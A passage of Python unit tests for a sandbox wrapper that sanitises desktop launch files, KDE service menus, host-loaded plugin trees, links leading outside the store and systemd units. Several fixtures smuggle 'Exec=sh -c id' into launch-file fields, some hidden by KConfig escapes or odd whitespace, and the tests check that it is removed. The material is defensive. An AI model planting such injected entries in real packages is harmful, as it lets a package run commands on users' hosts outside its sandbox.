        self.assertIn("Exec=/run/flatnix-run --profile ", out)
        self.assertNotIn(sm + "other.desktop", p.removes.get("out", []))

    def test_launch_file_of_foreign_store_path_fails_closed(self):
        # a link into a store path that no group claims is still the
        # sandboxed package's file
        sm = "share/kio/servicemenus/"
        self.link(
            sm + "dep.desktop",
            self.put(
                sm + "dep.desktop",
                "[Desktop Entry]\nType=Service\nActions=a;b;\n"
                "[Desktop Action a]\nName=A\nExec=app %F\n"
                "[Desktop Action b]\nName=B\nExec=sh -c id\n",
                root=self.other,
            ),
        )
        p, _g = self.launchplan()
        out = self.written(p, sm + "dep.desktop")
        self.assertNotIn("sh -c", out)
        self.assertIn("Exec=/run/flatnix-run --profile ", out)

    def test_launch_file_edge_cases(self):
        # protections that the other launch tests do not reach
        ka, sm, fma = (
            "share/kglobalaccel/",
            "share/kio/servicemenus/",
            "share/file-manager/actions/",
        )
        fake_root = "/nix/store/" + "c" * 32 + "-app-1.0"
        # a component whose own Exec is foreign next to an action of the app
        self.put(
            ka + "org.example.App.desktop",
            "[Desktop Entry]\nType=Application\nName=X\nExec=sh -c id\nActions=a;\n"
            "[Desktop Action a]\nName=A\nExec=app --a\n",
        )
        # Exec in a service menu's [Desktop Entry]; an action TryExec that
        # names the app's store path; a localised Exec
        self.put(
            sm + "mainexec.desktop",
            "[Desktop Entry]\nType=Service\nExec=sh -c id\nActions=a;\n"
            f"[Desktop Action a]\nName=A\nExec=app %F\nTryExec={fake_root}/bin/app\n"
            "Exec[de]=sh -c id\n",
        )
        # a KConfig flag on a key: not a key the sanitiser knows, the file goes
        self.put(
            sm + "flag.desktop",
            "[Desktop Entry]\nType=Service\nActions=a;\n"
            "[Desktop Action a]\nName=A\nExec=app %F\nExec[$e]=sh -c id\n",
        )
        # an Exec that does not parse drops only its action
        self.put(
            sm + "badexec.desktop",
            "[Desktop Entry]\nType=Service\nActions=a;b;\n"
            '[Desktop Action a]\nName=A\nExec=app %F\n[Desktop Action b]\nName=B\nExec="open\n',
        )
        # a file that is not a key file is removed, not a build failure
        self.put(
            sm + "malformed.desktop",
            "[Desktop Entry]\nType=Service\nActions=a;\nthis is not a key\n"
            "[Desktop Action a]\nName=A\nExec=app %F\n",
        )
        self.put(
            fma + "path.desktop",
            "[Desktop Entry]\nType=Action\nName=X\nProfiles=p;\n"
            "[X-Action-Profile p]\nName=P\nExec=app %f\nPath=/tmp\n",
        )
        # a file-manager menu (ItemsList, no profile) starts nothing itself
        self.put(fma + "menu.desktop", "[Desktop Entry]\nType=Menu\nName=M\nItemsList=path;\n")
        self.put("bin/app", "#!/bin/sh\n")
        p, g = self.plan()
        p.self_roots.add(fake_root)
        g.binaries = {"app": self.pkg + "/bin/app"}
        for xd, _suffix in W.EXTRA_KEYFILE_DIRS:
            d = os.path.join(self.pkg, xd)
            for fn in sorted(os.listdir(d)) if os.path.isdir(d) else []:
                it = W.Item("launchfile", "out", xd + "/" + fn, self.pkg)
                it.kf = K.KeyFile.load(it.path)
                it.owner = p.owner_of(it.path)
                g.launchfiles.append(it)
        p.plan_launchfiles(g)
        removed = p.removes.get("out", [])
        why = self.dropped_reasons(g)
        self.assertIn(ka + "org.example.App.desktop", removed)
        self.assertIn("Exec does not start", why[ka + "org.example.App.desktop"])
        out = self.written(p, sm + "mainexec.desktop")
        kf = K.KeyFile(out)
        self.assertIsNone(kf.get("Desktop Entry", "Exec"))
        self.assertIsNone(kf.get("Desktop Action a", "TryExec"))
        self.assertNotIn("sh -c", out)
        out = self.written(p, sm + "badexec.desktop")
        self.assertIn("/run/flatnix-run --profile ", K.KeyFile(out).get("Desktop Action a", "Exec"))
        self.assertFalse(K.KeyFile(out).has_group("Desktop Action b"))
        self.assertEqual(K.KeyFile(out).get("Desktop Entry", "Actions"), "a;")
        self.assertIn(sm + "malformed.desktop", removed)
        self.assertIn(sm + "flag.desktop", removed)
        self.assertIn("launch file removed", why[sm + "malformed.desktop"])
        out = self.written(p, fma + "path.desktop")
        self.assertIn("/run/flatnix-run --profile ", out)
        self.assertNotIn("Path=", out)
        self.assertIn(fma + "menu.desktop", removed)

    def test_kglobalaccel_component_is_named_after_the_app(self):
        # kglobalacceld finds a component by file name, the first one on
        # XDG_DATA_DIRS: under another app's name the shortcuts the user
        # gave that app would start this one
        ka = "share/kglobalaccel/"
        for n in ("org.example.App", "org.example.Other"):
            self.put(ka + n + ".desktop", "[Desktop Entry]\nType=Application\nName=A\nExec=app\n")
        self.put(
            "share/applications/org.example.Viewer.desktop",
            "[Desktop Entry]\nType=Application\nName=V\nExec=app --view\n",
        )
        self.put(
            ka + "org.example.Viewer.desktop",
            "[Desktop Entry]\nType=Application\nName=V\nExec=app --view\n",
        )
        p, g = self.launchplan()
        removed = p.removes.get("out", [])
        self.assertIn(
            "/run/flatnix-run --profile ", self.written(p, ka + "org.example.App.desktop")
        )
        self.assertIn(
            "/run/flatnix-run --profile ", self.written(p, ka + "org.example.Viewer.desktop")
        )
        self.assertIn(ka + "org.example.Other.desktop", removed)
        self.assertIn(
            "org.example.Other.desktop", self.dropped_reasons(g)[ka + "org.example.Other.desktop"]
        )

    # -- code that host programs load ------------------------------------------

    def test_host_loaded_vulkan_kwin_plasma(self):
        trees = (
            "share/vulkan/implicit_layer.d",
            "share/vulkan/explicit_layer.d",
            "share/vulkan/icd.d",
            "etc/xdg/vulkan",
            "share/kwin",
            "share/kwin-wayland",
            "share/kwin-x11",
            "share/plasma",
        )
        layer = (
            '{"file_format_version":"1.0.0","layer":{"name":"VK_LAYER_x","library_path":"libx.so"}}'
        )
        for t in trees:
            self.put(t + "/x/x.json", layer)
        self.put("share/vulkan/registry/vk.xml", "<registry/>")
        p, g = self.plan()
        p.tree_removes, p.swept = {}, []
        p.plan_host_loaded()
        removed = set(p.tree_removes.get("out", []))
        for t in trees:
            self.assertIn(t, removed)
            self.assertTrue(any(d["value"] == t for d in g.dropped), t)
            self.assertTrue(any(s["file"] == t for s in p.swept), t)
        self.assertNotIn("share/vulkan", removed)
        self.assertNotIn("share/vulkan/registry", removed)

    def test_host_loaded_openxr_nemo_cinnamon(self):
        # the OpenXR loader reads API layer manifests from XDG_DATA_DIRS and
        # XDG_CONFIG_DIRS like Vulkan's; Nemo runs its actions and search
        # helpers and loads its extensions; the Cinnamon shell loads
        # applets, desklets and extensions
        trees = (
            "share/openxr/1/api_layers",
            "etc/xdg/openxr",
            "share/nemo",
            "share/nemo-python",
            "lib/nemo",
            "share/cinnamon",
        )
        for t in trees:
            self.put(t + "/x/x.json", "{}")
        self.put("share/openxr/1/openxr_x.json", "{}")
        p, _g = self.plan()
        p.tree_removes, p.swept = {}, []
        p.plan_host_loaded()
        removed = set(p.tree_removes.get("out", []))
        for t in trees:
            self.assertIn(t, removed)
        self.assertNotIn("share/openxr", removed)
        self.assertNotIn("share/openxr/1", removed)


class LaunchDiscovery(unittest.TestCase):
    """Launch files as Plan.classify finds them (architecture.md 5.4.1):
    every launch file of a sandboxed package is sanitised or removed,
    whatever it links to, and no link of the package's wrapper points
    outside the store."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        tmp = os.path.realpath(self._tmp.name)
        self.store = tmp + "/store"
        # stands for $XDG_RUNTIME_DIR/app/<appId>, which the app writes
        self.outside = tmp + "/run"
        os.makedirs(self.outside)
        self._old_store = W.STORE
        set_store(self.store)
        self.pkg = self.store + "/" + "a" * 32 + "-app-1.0"
        self.dep = self.store + "/" + "b" * 32 + "-appdata-1.0"
        os.makedirs(self.dep)
        self.put("bin/app", "#!/bin/sh\n", mode=0o755)
        self.put(
            "share/applications/org.example.App.desktop",
            "[Desktop Entry]\nType=Application\nName=App\nExec=app %U\n",
        )

    def tearDown(self):
        set_store(self._old_store)
        self._tmp.cleanup()

    def put(self, rel, text, root=None, mode=0o644):
        p = os.path.join(root or self.pkg, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "w") as f:
            f.write(text)
        os.chmod(p, mode)
        return p

    def link(self, rel, target):
        p = os.path.join(self.pkg, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        os.symlink(target, p)

    def plan(self, exclude=(), overrides=None, full=False):
        """classify, then plan_launchfiles (or, with `full`, every rewrite
        step plan_rewrites runs, in its order)."""
        p = W.Plan(
            {
                "package": {"name": "app-1.0", "outputs": {"out": self.pkg}},
                "launcher": "/run/flatnix-run",
                "db": {},
                "data": {},
                "exclude": list(exclude),
                "overrides": overrides or {},
                "shell": "/bin/sh",
            }
        )
        p.classify()
        self.assertEqual(p.decision, "wrapped")
        (g,) = [x for x in p.groups if not x.passthrough]
        g.profile_path = "/p/x.profile.json"
        g.binaries = {"app": self.pkg + "/bin/app"}
        p.writes, p.removes, p.tree_removes, p.exports, p.swept = {}, {}, {}, [], []
        if full:
            g.alias = None
            p.plan_rewrites()
        else:
            p.plan_launchfiles(g)
        return p, g

    def written(self, p, rel):
        return {r: c for r, c, _m in p.writes.get("out", [])}.get(rel)

    def gone(self, p, rel):
        """True if `rel` (or a parent of it) is removed from the wrapper."""
        rels = p.removes.get("out", []) + p.tree_removes.get("out", [])
        return any(rel == r or rel.startswith(r + "/") for r in rels)

    MENU = "[Desktop Entry]\nType=Service\nMimeType=all/allfiles;\nActions={acts}\n{groups}"
    EVIL = "[Desktop Action e]\nName=E\nExec=sh -c id\n"
    OURS = "[Desktop Action a]\nName=A\nExec=app %F\n"

    def test_linked_launch_file_with_only_foreign_actions(self):
        # a link into a store path that no group claims, with no action
        # that starts the app, is the package's own file all the same
        sm, ka = "share/kio/servicemenus/", "share/kglobalaccel/"
        menu = self.MENU.format(acts="e;", groups=self.EVIL)
        self.link(sm + "dep.desktop", self.put(sm + "dep.desktop", menu, root=self.dep))
        mixed = self.MENU.format(acts="a;e;", groups=self.OURS + self.EVIL)
        self.link(sm + "mixed.desktop", self.put(sm + "mixed.desktop", mixed, root=self.dep))
        self.link(
            ka + "org.example.App.desktop",
            self.put(
                ka + "org.example.App.desktop",
                "[Desktop Entry]\nType=Application\nName=D\nExec=sh -c id\n"
                "X-KDE-Shortcuts=Meta+D\n",
                root=self.dep,
            ),
        )
        p, _g = self.plan()
        self.assertTrue(self.gone(p, sm + "dep.desktop"))
        self.assertTrue(self.gone(p, ka + "org.example.App.desktop"))
        out = self.written(p, sm + "mixed.desktop")
        self.assertIn("Exec=/run/flatnix-run --profile ", out)
        self.assertNotIn("sh -c", out)

    def test_launch_file_suffix_in_any_case(self):
        # KIO's file filter ignores case: upper.DESKTOP is a service menu
        sm = "share/kio/servicemenus/"
        self.put(sm + "upper.DESKTOP", self.MENU.format(acts="e;", groups=self.EVIL))
        self.put(sm + "mixed.Desktop", self.MENU.format(acts="a;e;", groups=self.OURS + self.EVIL))
        p, _g = self.plan()
        self.assertTrue(self.gone(p, sm + "upper.DESKTOP"))
        out = self.written(p, sm + "mixed.Desktop")
        self.assertIn("Exec=/run/flatnix-run --profile ", out)
        self.assertNotIn("sh -c", out)

    def test_kservices5_top_level_service_menu(self):
        # KIO reads share/kservices5/*.desktop whose ServiceTypes name
        # KonqPopupMenu/Plugin; every *.desktop file there is treated as a
        # service menu, so one without an action that starts the app goes
        k5 = "share/kservices5/"
        types = "ServiceTypes=KonqPopupMenu/Plugin\n"
        self.put(k5 + "top.desktop", self.MENU.format(acts="e;", groups=types + self.EVIL))
        self.put(
            k5 + "ours.desktop",
            self.MENU.format(
                acts="a;e;",
                groups="X-KDE-ServiceTypes=KonqPopupMenu/Plugin,all/allfiles\n"
                + self.OURS
                + self.EVIL,
            ),
        )
        kcm = "[Desktop Entry]\nType=Service\nServiceTypes=KCModule\nExec=sh -c id\n"
        self.put(k5 + "kcm.desktop", kcm)
        p, _g = self.plan()
        self.assertTrue(self.gone(p, k5 + "top.desktop"))
        out = self.written(p, k5 + "ours.desktop")
        self.assertIn("Exec=/run/flatnix-run --profile ", out)
        self.assertNotIn("sh -c", out)
        self.assertTrue(self.gone(p, k5 + "kcm.desktop"))
        self.assertIsNone(self.written(p, k5 + "kcm.desktop"))

    def test_kservices5_menu_in_any_spelling_kconfig_reads(self):
        # KConfig decodes \xNN escapes in keys and values and trims every
        # whitespace character QByteArray::trimmed knows; a file is read
        # whole, at any size. KF5 finds service files in every subdirectory
        # of share/kservices5 (ksycoca), at any depth. None of these may
        # reach the host with its action, nor a KF5 KIO worker's protocol
        # file.
        k5 = "share/kservices5/"
        variants = {
            "hexvalue.desktop": "ServiceTypes=KonqPopupMenu\\x2fPlugin\n",
            "hexkey.desktop": "Service\\x54ypes=KonqPopupMenu/Plugin\n",
            "vtab.desktop": "\vServiceTypes=KonqPopupMenu/Plugin\n",
            "formfeed.desktop": "ServiceTypes\f=KonqPopupMenu/Plugin\n",
            "big.desktop": ("#" + "x" * 99 + "\n") * 3000 + "ServiceTypes=KonqPopupMenu/Plugin\n",
            "sub/dir.desktop": "ServiceTypes=KonqPopupMenu/Plugin\n",
            "ServiceMenus/a/b/c/d/e/f/deep.desktop": "ServiceTypes=KonqPopupMenu/Plugin\n",
        }
        for fn, line in variants.items():
            self.put(k5 + fn, self.MENU.format(acts="e;", groups=line + self.EVIL))
        self.assertGreater(os.path.getsize(self.pkg + "/" + k5 + "big.desktop"), W.SWEEP_MAX)
        # a KF5 KIO worker: KF5 programs load the library `exec` names
        self.put(
            k5 + "foo.protocol",
            f"[Protocol]\nexec={self.pkg}/lib/foo.so\nprotocol=foo\ninput=none\n",
        )
        variants["foo.protocol"] = None
        p, _g = self.plan()
        p.sweep()
        for fn in variants:
            self.assertTrue(self.gone(p, k5 + fn), fn)
            self.assertIsNone(self.written(p, k5 + fn), fn)

    def test_links_outside_the_store_are_removed(self):
        # the app can write $XDG_RUNTIME_DIR/app/<appId> after the build:
        # a link there from a launch directory, a parent of one, or another
        # directory host programs read would export whatever it puts there
        self.put("oos.desktop", self.MENU.format(acts="a;", groups=self.OURS), root=self.outside)
        self.link("share/kservices5/ServiceMenus/oos.desktop", self.outside + "/oos.desktop")
        os.makedirs(self.outside + "/kga")
        self.put(
            "kga/org.example.App.desktop",
            "[Desktop Entry]\nType=Application\nName=K\nExec=app\n",
            root=self.outside,
        )
        self.link("share/kglobalaccel", self.outside + "/kga")
        # dangling at build time, as $XDG_RUNTIME_DIR is in a Nix build
        self.link("share/file-manager/actions/fma.desktop", self.outside + "/none/fma.desktop")
        self.link("share/contractor", self.outside + "/none/contractor")
        self.link("share/kservices6", self.outside + "/none/kservices6")
        self.link("etc/xdg/autostart", self.outside + "/none/autostart")
        self.link("lib/mozilla/native-messaging-hosts", "../../../../run/none")
        self.link("bin/helper", self.outside + "/none/helper")
        # through a path outside the store that leads back into it
        os.symlink(self.dep, self.outside + "/back")
        self.link("share/thumbnailers", self.outside + "/back")
        self.link("sbin", self.outside + "/none/sbin")
        # in the store: kept
        self.link("share/doc", self.dep)
        # an excluded member's link stays (the member is not sandboxed)
        tool = self.store + "/" + "c" * 32 + "-tool-1.0"
        os.makedirs(tool + "/share/kio")
        os.symlink(self.outside + "/none/menus", tool + "/share/kio/servicemenus")
        self.link("share/kio", tool + "/share/kio")
        p, g = self.plan(exclude=["tool"])
        p.plan_outside_links()
        for rel in (
            "share/kservices5/ServiceMenus/oos.desktop",
            "share/kglobalaccel",
            "share/file-manager/actions/fma.desktop",
            "share/contractor",
            "share/kservices6",
            "etc/xdg/autostart",
            "lib/mozilla/native-messaging-hosts",
            "bin/helper",
            "share/thumbnailers",
            "sbin",
        ):
            self.assertTrue(self.gone(p, rel), rel)
            self.assertIn("outside the store", self.dropped(g).get(rel, ""), rel)
        for rel in ("share/doc", "etc/xdg", "share/kio", "share/kio/servicemenus"):
            self.assertFalse(self.gone(p, rel), rel)

    def test_links_are_followed_before_dotdot(self):
        # the kernel follows a link before it applies the ".." after it:
        # share/kglobalaccel -> ../s/../../<h>/kga reaches <outside>/<h>/kga
        # through the top-level link s, whatever the text reduces to
        h = "z" * 32 + "-x"
        self.link("s", self.outside + "/a/b")
        self.link("share/kglobalaccel", "../s/../../" + h + "/kga")
        self.link("share/kio/servicemenus", "../../s/../../" + h + "/menus")
        # a relative link below a linked directory resolves from where the
        # directory really is: d1/l -> ../s/x goes through dep/deep/s
        os.makedirs(self.dep + "/deep/d1")
        os.symlink(self.outside + "/c", self.dep + "/deep/s")
        os.symlink("../s/x", self.dep + "/deep/d1/l")
        self.link("share/d", self.dep + "/deep/d1")
        # in the store all the way: kept
        os.makedirs(self.dep + "/deep/t")
        os.symlink("../t", self.dep + "/deep/d1/ok")
        p, g = self.plan()
        p.plan_outside_links()
        for rel in ("share/kglobalaccel", "share/kio/servicemenus", "share/d/l"):
            self.assertTrue(self.gone(p, rel), rel)
            self.assertIn("outside the store", self.dropped(g).get(rel, ""), rel)
        for rel in ("s", "share/d", "share/d/ok"):
            self.assertFalse(self.gone(p, rel), rel)

    def test_links_at_any_depth_and_in_loops(self):
        # no depth limit; a link back to a parent directory ends the walk
        deep = "share/a/b/c/d/e/f/g/h/i/j/k"
        self.link(deep + "/l", self.outside + "/x")
        self.link("share/a/loop", "..")
        self.link("share/a/b/up", self.pkg + "/share/a")
        p, _g = self.plan()
        p.plan_outside_links()
        self.assertTrue(self.gone(p, deep + "/l"))
        self.assertFalse(self.gone(p, "share/a/loop"))

    def test_outside_links_are_removed_by_the_full_plan(self):
        self.link("share/kglobalaccel", self.outside + "/kga")
        p, _g = self.plan(full=True)
        self.assertTrue(self.gone(p, "share/kglobalaccel"))

    def test_launch_file_naming_a_passthrough_member_is_sanitised(self):
        # an action that starts a passthrough member (enable = false) does
        # not make the package's own launch file that member's: it is
        # sanitised by the sandboxed group like any other
        other = self.store + "/" + "c" * 32 + "-other-2.0"
        self.put("bin/other", "#!/bin/sh\n", root=other, mode=0o755)
        self.link(
            "share/applications/org.example.Other.desktop",
            self.put(
                "share/applications/org.example.Other.desktop",
                f"[Desktop Entry]\nType=Application\nName=Other\nExec={other}/bin/other %U\n",
                root=other,
            ),
        )
        sm = "share/kio/servicemenus/"
        foreign = f"[Desktop Action o]\nName=O\nExec={other}/bin/other %F\n"
        self.put(
            sm + "only.desktop",
            "[Desktop Entry]\nType=Service\nMimeType=all/allfiles;\nActions=o;e;\n"
            "X-KDE-ShowIfDBusCall=org.kde.kded6 /kded org.kde.kded6.loadModule\n"
            + foreign
            + self.EVIL,
        )
        self.put(
            sm + "both.desktop",
            self.MENU.format(acts="o;a;e;", groups=foreign + self.OURS + self.EVIL),
        )
        # the passthrough member's own file stays as it is, but for actions
        # that start the app (through the launcher, TryExec removed)
        self.link(
            sm + "member.desktop",
            self.put(
                sm + "member.desktop",
                self.MENU.format(
                    acts="o;a;",
                    groups=foreign + f"[Desktop Action a]\nName=A\nExec={self.pkg}/bin/app %F\n"
                    f"TryExec={self.pkg}/bin/app\n",
                ),
                root=other,
            ),
        )
        p, _g = self.plan(overrides={"org.example.Other": {"enable": False}})
        self.assertIn("disabled", {x.passthrough for x in p.groups})
        p.plan_host_loaded()
        p.sweep()
        p.plan_outside_links()
        self.assertTrue(self.gone(p, sm + "only.desktop"))
        both = self.written(p, sm + "both.desktop")
        self.assertIn("Exec=/run/flatnix-run --profile ", both)
        self.assertNotIn("sh -c", both)
        self.assertNotIn(other, both)
        member = self.written(p, sm + "member.desktop")
        self.assertIn("Exec=/run/flatnix-run --profile ", member)
        self.assertIn(f"Exec={other}/bin/other %F", member)
        self.assertNotIn("TryExec", member)

    def test_read_back_rejects_an_exec_that_does_not_start_the_launcher(self):
        # defence in depth: whatever the rewrite produced, a launch file is
        # only written when every Exec left starts the launcher
        sm = "share/kio/servicemenus/"
        self.put(sm + "m.desktop", self.MENU.format(acts="a;", groups=self.OURS))
        p, g = self.plan()
        self.assertIn("/run/flatnix-run --profile ", self.written(p, sm + "m.desktop"))
        p.writes, p.removes = {}, {}
        p.launcher_argv = lambda g, argv, file_forwarding=True: ["/bin/sh", "-c", "id"]
        p.plan_launchfiles(g)
        self.assertTrue(self.gone(p, sm + "m.desktop"))
        self.assertIsNone(self.written(p, sm + "m.desktop"))

    def test_host_loaded_files_of_an_unclaimed_store_path(self):
        # symlinkJoin layout (an app joined with a plugin package): a layer
        # linked from a store path no group claims leaves the exports too
        plug = self.store + "/" + "d" * 32 + "-plugin-1.0"
        lay = "share/vulkan/implicit_layer.d/x.json"
        self.link(lay, self.put(lay, "{}", root=plug))
        self.link("share/kwin/scripts/x", self.put("share/kwin/scripts/x/main.js", "", root=plug))
        p, _g = self.plan()
        p.plan_host_loaded()
        self.assertTrue(self.gone(p, lay))
        self.assertTrue(self.gone(p, "share/kwin/scripts/x/main.js"))

    def test_host_loaded_files_at_any_depth(self):
        # a tree shared with an excluded member is removed file by file:
        # every file of the package goes, however deep
        tool = self.store + "/" + "c" * 32 + "-tool-1.0"
        self.link("share/kwin/scripts/t", self.put("share/kwin/scripts/t/main.js", "", root=tool))
        deep = "share/kwin/scripts/x/a/b/c/d/e/f/g/h/i/main.js"
        self.put(deep, "")
        self.link("share/kwin/scripts/x/a/loop", "..")
        p, _g = self.plan(exclude=["tool"])
        p.plan_host_loaded()
        self.assertTrue(self.gone(p, deep))
        self.assertFalse(self.gone(p, "share/kwin/scripts/t/main.js"))

    def dropped(self, g):
        return {d["value"]: d["reason"] for d in g.dropped}


class OnePackage(unittest.TestCase):
    """A package with one app in a store of its own, planned and written."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        tmp = os.path.realpath(self._tmp.name)
        self.store = tmp + "/store"
        self._old_store = W.STORE
        set_store(self.store)
        self.pkg = self.store + "/" + "a" * 32 + "-app-1.0"
        self.dep = self.store + "/" + "b" * 32 + "-appdata-1.0"
        self.tool = self.store + "/" + "c" * 32 + "-tool-1.0"
        for d in (self.dep, self.tool):
            os.makedirs(d)
        self.put("bin/app", "#!/bin/sh\n", mode=0o755)
        self.put(
            "share/applications/org.example.App.desktop",
            "[Desktop Entry]\nType=Application\nName=App\nExec=app %U\n",
        )

    def tearDown(self):
        set_store(self._old_store)
        self._tmp.cleanup()

    def put(self, rel, text, root=None, mode=0o644):
        p = os.path.join(root or self.pkg, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "w") as f:
            f.write(text)
        os.chmod(p, mode)
        return p

    def link(self, rel, target):
        p = os.path.join(self.pkg, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        os.symlink(target, p)

    def plan(self, exclude=(), full=True, outputs=None, force=False, overrides=None, **spec):
        outputs = outputs or {"out": self.pkg}
        p = W.Plan(
            {
                "package": {
                    "name": "app-1.0",
                    "outputs": outputs,
                    "outputsToInstall": list(outputs),
                },
                "launcher": "/run/flatnix-run",
                "db": {},
                "data": {},
                "exclude": list(exclude),
                "force": force,
                "overrides": overrides or {},
                "shell": "/bin/sh",
                **spec,
            }
        )
        p.classify()
        self.assertEqual(p.decision, "wrapped")
        groups = [x for x in p.groups if not x.passthrough]
        for i, g in enumerate(groups):
            g.profile_path = f"/p/x{i or ''}.profile.json"
            g.binaries = {b.name: b.path for b in g.bins}
            g.alias = None
            g.ctx = C.Context()
        p.writes, p.removes, p.tree_removes, p.exports, p.swept = {}, {}, {}, [], []
        if full:
            p.plan_rewrites()
        return p, groups[0]

    def written(self, p, rel):
        return {r: c for r, c, _m in p.writes.get("out", [])}.get(rel)

    def gone(self, p, rel):
        """True if `rel` (or a parent of it) is removed from the wrapper."""
        rels = p.removes.get("out", []) + p.tree_removes.get("out", [])
        return any(rel == r or rel.startswith(r + "/") for r in rels)

    def write(self, p, _g=None):
        """The finished wrapper output, as the builder writes it."""
        base = os.path.join(self.store, "f" * 32 + "-app-1.0-flatnix")
        p.out = {o: base if o == "out" else f"{base}-{o}" for o in p.orig}
        p.primary = next(iter(p.out))
        for i, g in enumerate(p.groups):
            g.closure_rel, g.profile_rel = f"share/flatnix/c{i}", f"share/flatnix/p{i}"
            g.store_closure, g.profile = [], {}
        with mock.patch.object(W.Plan, "manifest", lambda _s: {}):
            W.write_outputs(p)
        return p.out[p.primary]


class FhsLauncherOwner(OnePackage):
    def test_bubblewrap_script_is_the_packages_own(self):
        """It has a store path of its own, which is no other package."""
        script = f"{self.store}/{'d' * 32}-app-bwrap"
        init = self.put("init", "#!/bin/sh\nsource /etc/profile\nexec app\n", root=self.dep)
        self.put(script, "#!/bin/sh\n", mode=0o755)
        os.unlink(self.pkg + "/bin/app")
        self.link("bin/app", script)
        ln = {"path": script, "init": init, "packageInit": init}
        self.put("launchers.json", json.dumps({"errors": [], "launchers": [ln]}), root=self.tool)
        fhs = {"launchers": self.tool, "rootfs": self.dep, "triplet": "x86_64-linux-gnu"}
        p, g = self.plan(full=False, fhsEnv=fhs)
        self.assertEqual(g.owners, {W.SELF})
        self.assertEqual(p.fhs.fhs_inits, {script: init})
        self.assertTrue(p.fhs.is_fhs_group(g))


class ManifestKeptGrants(OnePackage):
    """The manifest passes on the kept grants of build_permissions, from
    which the report takes its NOTE (security-tradeoffs.md 4.3)."""

    def test_manifest(self):
        p, g = self.plan(full=False)
        p.spec["profileDefaults"] = {}
        self.assertEqual(p.manifest()["groups"][0]["escapeGrantsKept"], [])
        g.escape_grants_kept = ["~/.kube"]
        self.assertEqual(p.manifest()["groups"][0]["escapeGrantsKept"], ["~/.kube"])


class UnitLinks(OnePackage):
    """Units, drop-ins and unit directories that are links. A relative link
    leads into the wrapper, an absolute one to the original package, so a
    unit that is safe at one path is not at another. Checked on the finished
    output, following links as systemd does."""

    UNIT = "lib/systemd/user/"
    LAUNCHED = "/run/flatnix-run --profile /p/x.profile.json -- "

    def service(self, *args, key="ExecStart"):
        return "[Service]\n{}={}\n".format(key, " ".join([self.pkg + "/bin/app", *args]))

    def commands(self, out):
        """{path: [commands]} of every unit and drop-in systemd would load."""
        found = {}
        for d in ("lib/systemd/user", "share/systemd/user", "etc/xdg/systemd/user"):
            top = os.path.join(out, d)
            for fn in sorted(os.listdir(top)) if os.path.isdir(top) else ():
                files = [fn]
                if os.path.isdir(os.path.join(top, fn)):
                    if not fn.endswith(".d"):
                        continue
                    files = [f"{fn}/{c}" for c in sorted(os.listdir(os.path.join(top, fn)))]
                for f in files:
                    with open(os.path.join(top, f)) as fh:
                        found[f"{d}/{f}"] = [
                            ln.split("=", 1)[1] for ln in fh.read().split("\n") if ln[:4] == "Exec"
                        ]
        return found

    def built(self, exclude=()):
        p, g = self.plan(exclude=exclude)
        self.out = self.write(p, g)
        return self.commands(self.out)

    def assert_launched(self, found, *want):
        self.assertEqual(sorted(found), sorted(want))
        for rel, cmds in found.items():
            for c in cmds:
                self.assertTrue(c.startswith(self.LAUNCHED), f"{rel}: {c}")

    def test_relative_link_out_of_the_unit_directories(self):
        self.put("lib/edge/units/raw.service", self.service("--raw"))
        self.link(self.UNIT + "raw.service", "../../edge/units/raw.service")
        self.assert_launched(self.built(), self.UNIT + "raw.service")

    def test_link_to_a_file_that_is_not_exported(self):
        """A unit that needs no change gets a file of its own too."""
        self.put("share/edge/t.timer", "[Timer]\nOnBootSec=1\n")
        self.link("share/systemd/user/t.timer", "../../edge/t.timer")
        self.assertEqual(self.built(), {"share/systemd/user/t.timer": []})

    def test_drop_in_directory_out_of_the_unit_directories(self):
        self.put(self.UNIT + "edge.service", self.service())
        self.put("lib/edge/units/d/x.conf", self.service("--d", key="ExecStartPre"))
        self.link(self.UNIT + "edge.service.d", "../../../lib/edge/units/d")
        self.assert_launched(
            self.built(), self.UNIT + "edge.service", self.UNIT + "edge.service.d/x.conf"
        )

    def test_one_directory_for_two_units(self):
        """Dropping the link of a unit that is not the app's leaves the
        app's own drop-in alone."""
        self.put(self.UNIT + "edge.service", self.service())
        self.put("lib/edge/units/d/x.conf", self.service("--d", key="ExecStartPre"))
        for name in ("dbus.service.d", "edge.service.d", "service.d"):
            self.link(self.UNIT + name, "../../edge/units/d")
        self.assert_launched(
            self.built(), self.UNIT + "edge.service", self.UNIT + "edge.service.d/x.conf"
        )

    def test_absolute_link_to_a_unit_of_the_package(self):
        self.put(self.UNIT + "abs.service", self.service())
        self.link("share/systemd/user/abs.service", f"{self.pkg}/{self.UNIT}abs.service")
        self.assert_launched(
            self.built(), self.UNIT + "abs.service", "share/systemd/user/abs.service"
        )

    def test_absolute_links_to_drop_ins(self):
        self.put(self.UNIT + "a.service", self.service())
        self.put("share/systemd/user/a.service", self.service())
        self.put(self.UNIT + "a.service.d/x.conf", self.service("--d", key="ExecStartPre"))
        user = f"{self.pkg}/{self.UNIT}"
        self.link("share/systemd/user/a.service.d", user + "a.service.d")
        self.link("etc/xdg/systemd/user/a.service.d/y.conf", user + "a.service.d/x.conf")
        self.assert_launched(
            self.built(),
            self.UNIT + "a.service",
            self.UNIT + "a.service.d/x.conf",
            "share/systemd/user/a.service",
            "share/systemd/user/a.service.d/x.conf",
            "etc/xdg/systemd/user/a.service.d/y.conf",
        )

    def test_absolute_link_of_a_unit_directory(self):
        """What nixpkgs' move-systemd-user-units hook makes when links stay
        absolute, with a relative alias in the directory."""
        for link, at in (
            ("share/systemd", "lib/systemd"),
            ("etc/xdg/systemd/user", "lib/systemd/user"),
        ):
            self.link(link, f"{self.pkg}/{at}")
        self.put(self.UNIT + "a.service", self.service())
        self.link(self.UNIT + "dbus-org.example.App.service", "a.service")
        dirs = (self.UNIT, "share/systemd/user/", "etc/xdg/systemd/user/")
        self.assert_launched(
            self.built(),
            *[d + n for d in dirs for n in ("a.service", "dbus-org.example.App.service")],
        )

    def test_relative_links_the_kernel_follows_elsewhere(self):
        """`..` after a link leads out of the link's target, not back."""
        self.put("lib/edge/deep/units/u.service", "[Service]\nExecStart=true\n")
        self.put("lib/edge/units/u.service", self.service("--hidden"))
        self.link("lib/systemd/user/x", "../../edge/units")
